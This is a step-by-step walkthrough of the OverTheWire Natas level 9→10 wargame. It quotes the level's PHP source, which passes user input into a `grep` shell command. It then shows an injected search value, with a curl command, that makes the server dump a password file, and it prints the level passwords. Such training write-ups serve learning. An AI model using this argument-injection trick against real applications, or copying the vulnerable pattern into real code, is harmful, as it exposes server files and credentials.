---
title: "OverTheWire Natas — Level 9 → 10"
description: "A step by step tutorial for OverTheWire Natas Level 9 → 10."
pubDate: "2024-02-20"
slug: "overTheWire-Natas-Level-9-to-10"
category: "Web"
series: "natas"
seriesOrder: 10
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "command-injection", "regex-bypass"]
officialUrl: "https://overthewire.org/wargames/natas/natas10.html"
comments: true
readingTime: 1
---

## Login

URL: [http://natas10.natas.labs.overthewire.org](http://natas10.natas.labs.overthewire.org)  
Credentials: **natas10:t7I5VHvpa14sJTUGV0cbEsbYfFP2dmOu**

```bash
# Using curl (optional):
curl -u natas10:t7I5VHvpa14sJTUGV0cbEsbYfFP2dmOu http://natas10.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-9-to-10/homepage.jpg)

## Task

The page provides a **search box** again. But unlike level 9, it restricts some characters.

## A little bit of Theory

From the source (`index-source.html`):

```php
<?php
$key = "";
if (array_key_exists("needle", $_REQUEST)) {
  $key = $_REQUEST["needle"];
}
if ($key != "") {
  if (preg_match('/[;|&]/',$key)) {
    print "Input contains an illegal character!";
  } else {
    passthru("grep -i $key dictionary.txt");
  }
}
```

* Characters `;`, `|`, `&` are **blocked**.
* But we can still exploit **grep** with regex.
* Trick: use `.*` (regex wildcard) before the file path → grep will print the file contents.

**Further reading:**

* <a href="https://www.php.net/manual/en/function.preg-match.php" target="_blank" rel="noopener">PHP: `preg_match`</a>
* <a href="https://owasp.org/www-community/attacks/Command_Injection" target="_blank" rel="noopener">OWASP: Command Injection</a>

## Solution

1. **Inspect the code** and notice blocked symbols but not filenames.

   ![source](/assets/images/natas/level-9-to-10/code.jpg)

2. **Exploit grep with regex**:

   In the search field, enter:

   ```
   .* /etc/natas_webpass/natas11
   ```

   Or with curl:

   ```bash
   curl -u natas10:t7I5VHvpa14sJTUGV0cbEsbYfFP2dmOu \
     --data-urlencode 'needle=.* /etc/natas_webpass/natas11' \
     http://natas10.natas.labs.overthewire.org/
   ```

3. **Read the output**: the password file is echoed directly.

   ![success](/assets/images/natas/level-9-to-10/success.jpg)

## Password

```
UJdqkK1pTu6VLt9UHWAgRZz6sVUZ3lEk
```

**Troubleshooting**

* Got “illegal character” message? → Avoid `;`, `|`, `&`. Stick to regex tricks.
* Still seeing empty results? → Make sure you prepend `.*` (it matches everything).
* Curl not working? → Add `--data-urlencode` to properly encode special chars.

---

**Nice 🎉** You bypassed the filter by using grep regex and dumped the next password. Onward to **natas11**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)


